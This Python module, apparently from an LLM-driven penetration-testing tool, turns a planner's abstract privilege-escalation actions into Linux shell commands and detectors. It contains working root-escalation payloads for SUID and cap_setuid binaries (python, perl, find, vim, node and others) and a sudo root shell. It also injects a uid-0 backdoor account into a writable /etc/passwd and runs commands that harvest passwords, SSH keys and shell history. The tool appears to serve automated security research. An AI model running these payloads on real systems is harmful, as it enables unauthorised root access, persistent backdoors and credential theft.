"""Domain knowledge that maps the PDDL planner's abstract actions onto the Linux target.

The planner (Fast Downward) decides *which* action to take; this module is the deterministic,
LLM-free half of the "perception + grounding" layer that turns an action into shell commands and
turns shell output back into PDDL facts:

* **enumeration commands** – the concrete commands that probe a category (``sudo -l``,
  ``find / -perm -4000`` …), each ending with a sentinel-emitting probe where a crisp deterministic
  signal is possible (e.g. ``test -w /etc/passwd``);
* **detectors** – ``detect(output) -> (vector_found, evidence)`` read that output and decide whether
  the category yielded an exploitable vector (this sets/clears the ``vec-*`` fact the planner keys
  off); and
* **grounding** – ``ground(evidence, ctx) -> [commands]`` produce the exploit commands for the
  common, unambiguous cases (sudo ``NOPASSWD: ALL``, GTFOBins SUID/capability binaries, a writable
  ``/etc/passwd``).

Everything here is pure and side-effect-free, so it is unit-tested without a target or an LLM. The
use-case consults the LLM only when a detector is uncertain or ``ground`` returns nothing — never to
*decide what to do*, which is the planner's job alone.
"""

from __future__ import annotations

import re
import shlex
from dataclasses import dataclass, field
from typing import Callable, List, Optional, Tuple

from hackingBuddyGPT.utils.shell_root_detection import strip_ansi

# ----------------------------------------------------------------------------------------------
# Sentinels the enumeration commands print so perception has an unambiguous deterministic signal.
# ----------------------------------------------------------------------------------------------
PASSWD_WRITABLE = "HBGPT_PASSWD_WRITABLE"
SHADOW_WRITABLE = "HBGPT_SHADOW_WRITABLE"

# A grounding context: the few live facts a grounding function may need. Kept tiny and explicit so
# grounding stays a pure function of (evidence, context) and is trivial to unit-test.
@dataclass(frozen=True)
class GroundingContext:
    username: str
    password: str
    target_user: str = "root"


Detector = Callable[[str], Tuple[bool, str]]
Grounder = Callable[[str, GroundingContext], List[str]]


@dataclass
class Category:
    """One privilege-escalation category, tying a PDDL action group to target interaction.

    ``name`` matches the suffix of the PDDL predicates/actions (``sudo`` -> ``enumerate-sudo`` /
    ``exploit-sudo`` / ``vec-sudo`` / ``enum-sudo`` / ``exhausted-sudo``). ``exploit_action`` is kept
    explicit because one category (``creds``) uses a differently-named action (``reuse-creds``).
    """

    name: str
    exploit_action: str
    enum_commands: List[str]
    detect: Detector
    ground: Optional[Grounder] = None
    # When the deterministic detector says "no vector", should the use-case still ask the LLM to
    # read the output? True for fuzzy categories (creds, cron) whose signal regexes cannot catch.
    llm_perception_fallback: bool = False
    _needs_llm_grounding: bool = field(default=False)

    @property
    def enum_action(self) -> str:
        return f"enumerate-{self.name}"

    @property
    def vec(self) -> str:
        return f"vec-{self.name}"

    @property
    def enum_fact(self) -> str:
        return f"enum-{self.name}"

    @property
    def exhausted_fact(self) -> str:
        return f"exhausted-{self.name}"


# ==================================================================================================
# GTFOBins-style payload tables (abbreviated, high-signal subset). Each payload runs ``id`` so the
# shared root detector (uid=0/euid=0 in the output) can verify success without a second probe.
# ==================================================================================================

# SUID binaries that spawn a shell/execute with the file owner's (root's) privileges. The payload is
# the command to run *against the discovered absolute path* (substituted for {path}).
GTFOBINS_SUID: dict[str, str] = {
    "bash": "{path} -p -c 'id'",
    "sh": "{path} -p -c 'id'",
    "dash": "{path} -p -c 'id'",
    "find": "{path} . -exec /bin/sh -p -c 'id' \\; -quit",
    "nmap": "echo 'os.execute(\"/bin/sh -p -c id\")' | {path} --script=/dev/stdin",
    "vim": "{path} -c ':py3 import os; os.setuid(0); os.system(\"id\")' -c ':q!'",
    "python": "{path} -c 'import os; os.setuid(0); os.system(\"id\")'",
    "python3": "{path} -c 'import os; os.setuid(0); os.system(\"id\")'",
    "perl": "{path} -e 'use POSIX (setuid); POSIX::setuid(0); system(\"id\");'",
    "awk": "{path} 'BEGIN {{system(\"id\")}}'",
    "gawk": "{path} 'BEGIN {{system(\"id\")}}'",
    "env": "{path} /bin/sh -p -c 'id'",
    "cp": None,  # file-overwrite primitive; handled via writable-passwd path, LLM for specifics
    "less": "{path} /etc/profile; !id",
    "more": "{path} /etc/profile; !id",
    "nano": None,
    "node": "{path} -e 'process.setuid(0); require(\"child_process\").execSync(\"id\",{{stdio:\"inherit\"}})'",
    "php": "{path} -r \"posix_setuid(0); system('id');\"",
    "ruby": "{path} -e 'Process::Sys.setuid(0); exec \"id\"'",
}

# Binaries that, with cap_setuid, can drop to uid 0 themselves. Payload substitutes {path}.
CAP_SETUID_PAYLOADS: dict[str, str] = {
    "python": "{path} -c 'import os; os.setuid(0); os.system(\"id\")'",
    "python3": "{path} -c 'import os; os.setuid(0); os.system(\"id\")'",
    "perl": "{path} -e 'use POSIX (setuid); POSIX::setuid(0); system(\"id\");'",
    "ruby": "{path} -e 'Process::Sys.setuid(0); exec \"id\"'",
    "node": "{path} -e 'process.setuid(0); require(\"child_process\").execSync(\"id\",{{stdio:\"inherit\"}})'",
    "php": "{path} -r \"posix_setuid(0); system('id');\"",
}

_UID0 = re.compile(r"\b(?:e)?uid=0\(")
_SUDO_ALL = re.compile(r"\(\s*ALL(\s*:\s*ALL)?\s*\)\s*(NOPASSWD:\s*)?ALL", re.IGNORECASE)
_SUDO_NOPASSWD_ENTRY = re.compile(r"\(\s*[^)]*\)\s*NOPASSWD:\s*(?P<cmds>.+)", re.IGNORECASE)
_SUID_PATH = re.compile(r"^(/[^\s]+)", re.MULTILINE)
_CAP_LINE = re.compile(r"^(?P<path>/\S+)\s+.*cap_setuid", re.MULTILINE | re.IGNORECASE)


def _basename(path: str) -> str:
    return path.rstrip("/").split("/")[-1]


def _lookup(path: str, table: dict) -> Optional[str]:
    """Resolve a discovered binary path to a payload-table key, version-tolerantly.

    ``/usr/bin/python3.11`` -> ``python3`` -> ``python``: try the exact basename first, then the
    basename with any trailing version (digits/dots) stripped, so ``perl5``/``python3.11`` still map
    to their GTFOBins recipe. Returns the key whose payload is non-empty, else ``None``.
    """
    base = _basename(path)
    candidates = [base]
    stripped = re.match(r"^([a-zA-Z]+)", base)
    if stripped:
        candidates.append(stripped.group(1))  # e.g. python3.11 -> python, perl5 -> perl
    for key in candidates:
        if key in table and table[key]:
            return key
    return None


# ----------------------------------------------------------------------------------------------
# detectors -- read enumeration output into (vector_found, evidence)
# ----------------------------------------------------------------------------------------------
def detect_sudo(output: str) -> Tuple[bool, str]:
    """Exploitable when sudo grants ALL (``(ALL) ALL`` / ``(ALL : ALL) ALL``) or any ``NOPASSWD:``
    entry. We require a password-free or all-powerful rule, since those are escalatable without
    further credentials; a plain password-gated single-command rule is left to the LLM."""
    text = strip_ansi(output)
    if _SUDO_ALL.search(text):
        return True, text.strip()
    if _SUDO_NOPASSWD_ENTRY.search(text):
        return True, text.strip()
    return False, ""


def detect_suid(output: str) -> Tuple[bool, str]:
    """Exploitable when any discovered SUID path's basename is a known GTFOBins shell/exec binary."""
    text = strip_ansi(output)
    hits = [p for p in _SUID_PATH.findall(text) if _lookup(p, GTFOBINS_SUID)]
    if hits:
        return True, "\n".join(hits)
    return False, ""


def detect_capabilities(output: str) -> Tuple[bool, str]:
    """Exploitable when a binary carries ``cap_setuid`` and we know a setuid payload for it."""
    text = strip_ansi(output)
    hits = [m.group("path") for m in _CAP_LINE.finditer(text) if _lookup(m.group("path"), CAP_SETUID_PAYLOADS)]
    if hits:
        return True, "\n".join(hits)
    return False, ""


def detect_writable_passwd(output: str) -> Tuple[bool, str]:
    """Deterministic: the enumeration command prints a sentinel iff /etc/passwd or /etc/shadow is
    writable by us."""
    if PASSWD_WRITABLE in output:
        return True, PASSWD_WRITABLE
    if SHADOW_WRITABLE in output:
        return True, SHADOW_WRITABLE
    return False, ""


def detect_creds(output: str) -> Tuple[bool, str]:
    """Best-effort deterministic pass for obvious secrets; the use-case also runs an LLM fallback."""
    text = strip_ansi(output)
    patterns = [
        r"BEGIN (?:OPENSSH|RSA|DSA|EC) PRIVATE KEY",
        r"(?i)password\s*[=:]\s*\S+",
        r"(?i)passwd\s*[=:]\s*\S+",
    ]
    for pat in patterns:
        m = re.search(pat, text)
        if m:
            return True, m.group(0)
    return False, ""


def detect_cron(output: str) -> Tuple[bool, str]:
    """A root cron job that runs a path under a world-writable location is the clear deterministic
    signal; subtler cases (a writable script elsewhere) are deferred to the LLM fallback."""
    text = strip_ansi(output)
    for line in text.splitlines():
        if re.search(r"\broot\b", line) and re.search(r"/(tmp|dev/shm|var/tmp)/\S+", line):
            return True, line.strip()
    return False, ""


def detect_kernel(output: str) -> Tuple[bool, str]:
    """Kernel exploitation is the last-resort category; we optimistically report a vector (carrying
    the ``uname``/release evidence) and let the bounded exploit attempt decide. Its high cost means
    the planner only reaches it once everything cheaper is exhausted."""
    text = strip_ansi(output).strip()
    return (bool(text), text)


# ----------------------------------------------------------------------------------------------
# grounding -- produce exploit command(s) for the unambiguous cases
# ----------------------------------------------------------------------------------------------
def ground_sudo(evidence: str, ctx: GroundingContext) -> List[str]:
    """``sudo NOPASSWD: ALL`` / ``(ALL) ALL`` -> become root non-interactively, then confirm.

    For a specific ``NOPASSWD: <binary>`` rule we leave grounding to the LLM (the GTFOBins recipe is
    binary-specific); only the all-powerful case is grounded deterministically here.
    """
    if _SUDO_ALL.search(evidence):
        # -n: never prompt (it is NOPASSWD); run id through a root shell to prove uid=0.
        return ["sudo -n /bin/sh -c id"]
    return []  # specific-binary sudo rules -> LLM grounding


def ground_suid(evidence: str, ctx: GroundingContext) -> List[str]:
    """Pick the first discovered GTFOBins SUID binary and emit its payload against the real path."""
    for path in evidence.splitlines():
        path = path.strip()
        key = _lookup(path, GTFOBINS_SUID)
        if key:
            return [GTFOBINS_SUID[key].format(path=path)]
    return []


def ground_capabilities(evidence: str, ctx: GroundingContext) -> List[str]:
    for path in evidence.splitlines():
        path = path.strip()
        key = _lookup(path, CAP_SETUID_PAYLOADS)
        if key:
            return [CAP_SETUID_PAYLOADS[key].format(path=path)]
    return []


def ground_writable_passwd(evidence: str, ctx: GroundingContext) -> List[str]:
    """Inject a uid-0 account into a writable ``/etc/passwd``, then ``su`` into it.

    The trick that makes this work with the existing interactive connector (which auto-answers a
    password prompt with the *low-priv* password): we set the injected account's password to the
    low-priv user's own password, so the connector's auto-answer logs us straight into the uid-0
    account. The hash is produced with ``openssl passwd`` (falling back to ``perl``), both commonly
    present; if neither is, the detector still fired and the LLM grounding path can take over.
    """
    if SHADOW_WRITABLE in evidence and PASSWD_WRITABLE not in evidence:
        return []  # /etc/shadow-only writable: replacing root's hash is LLM-grounded
    user = "hbgpt"
    pw = ctx.password
    q_pw = shlex.quote(pw)
    # Build: HASH=$(openssl passwd -1 PW 2>/dev/null || perl -e 'print crypt("PW","hb")');
    #        echo "hbgpt:HASH:0:0:root:/root:/bin/bash" >> /etc/passwd ; su hbgpt -c id
    make_hash = f"HASH=$(openssl passwd -1 {q_pw} 2>/dev/null || perl -e 'print crypt({q_pw},\"hb\")')"
    append = f'echo "{user}:$HASH:0:0:root:/root:/bin/bash" >> /etc/passwd'
    confirm = f"su {user} -c id"
    return [f"{make_hash} && {append} && {confirm}"]


# ==================================================================================================
# Category registry -- the single list the use-case and the problem builder iterate over.
# ==================================================================================================
def build_categories() -> List[Category]:
    return [
        Category(
            name="sudo",
            exploit_action="exploit-sudo",
            enum_commands=["sudo -n -l 2>/dev/null || sudo -l 2>/dev/null"],
            detect=detect_sudo,
            ground=ground_sudo,
        ),
        Category(
            name="suid",
            exploit_action="exploit-suid",
            enum_commands=["find / -perm -4000 -type f 2>/dev/null"],
            detect=detect_suid,
            ground=ground_suid,
        ),
        Category(
            name="capabilities",
            exploit_action="exploit-capabilities",
            enum_commands=["getcap -r / 2>/dev/null"],
            detect=detect_capabilities,
            ground=ground_capabilities,
        ),
        Category(
            name="writable-passwd",
            exploit_action="exploit-writable-passwd",
            enum_commands=[
                f"test -w /etc/passwd && echo {PASSWD_WRITABLE}; test -w /etc/shadow && echo {SHADOW_WRITABLE}; "
                "ls -l /etc/passwd /etc/shadow"
            ],
            detect=detect_writable_passwd,
            ground=ground_writable_passwd,
        ),
        Category(
            name="creds",
            exploit_action="reuse-creds",
            enum_commands=[
                "cat /etc/passwd 2>/dev/null; "
                "grep -rIl --include=*.conf -e password -e passwd /etc 2>/dev/null | head -n 20; "
                "ls -la ~/.ssh 2>/dev/null; cat ~/.bash_history 2>/dev/null | tail -n 50"
            ],
            detect=detect_creds,
            ground=None,  # reuse is credential-specific -> LLM grounding
            llm_perception_fallback=True,
        ),
        Category(
            name="cron",
            exploit_action="exploit-cron",
            enum_commands=["cat /etc/crontab 2>/dev/null; ls -la /etc/cron.* 2>/dev/null; crontab -l 2>/dev/null"],
            detect=detect_cron,
            ground=None,  # writing the payload + waiting for the tick -> LLM grounding
            llm_perception_fallback=True,
        ),
        Category(
            name="kernel",
            exploit_action="exploit-kernel",
            enum_commands=["uname -a; cat /etc/os-release 2>/dev/null; cat /proc/version 2>/dev/null"],
            detect=detect_kernel,
            ground=None,  # choosing/compiling a kernel exploit -> LLM grounding
        ),
    ]


def categories_by_enum_action(categories: List[Category]) -> dict[str, Category]:
    return {c.enum_action: c for c in categories}


def categories_by_exploit_action(categories: List[Category]) -> dict[str, Category]:
    return {c.exploit_action: c for c in categories}
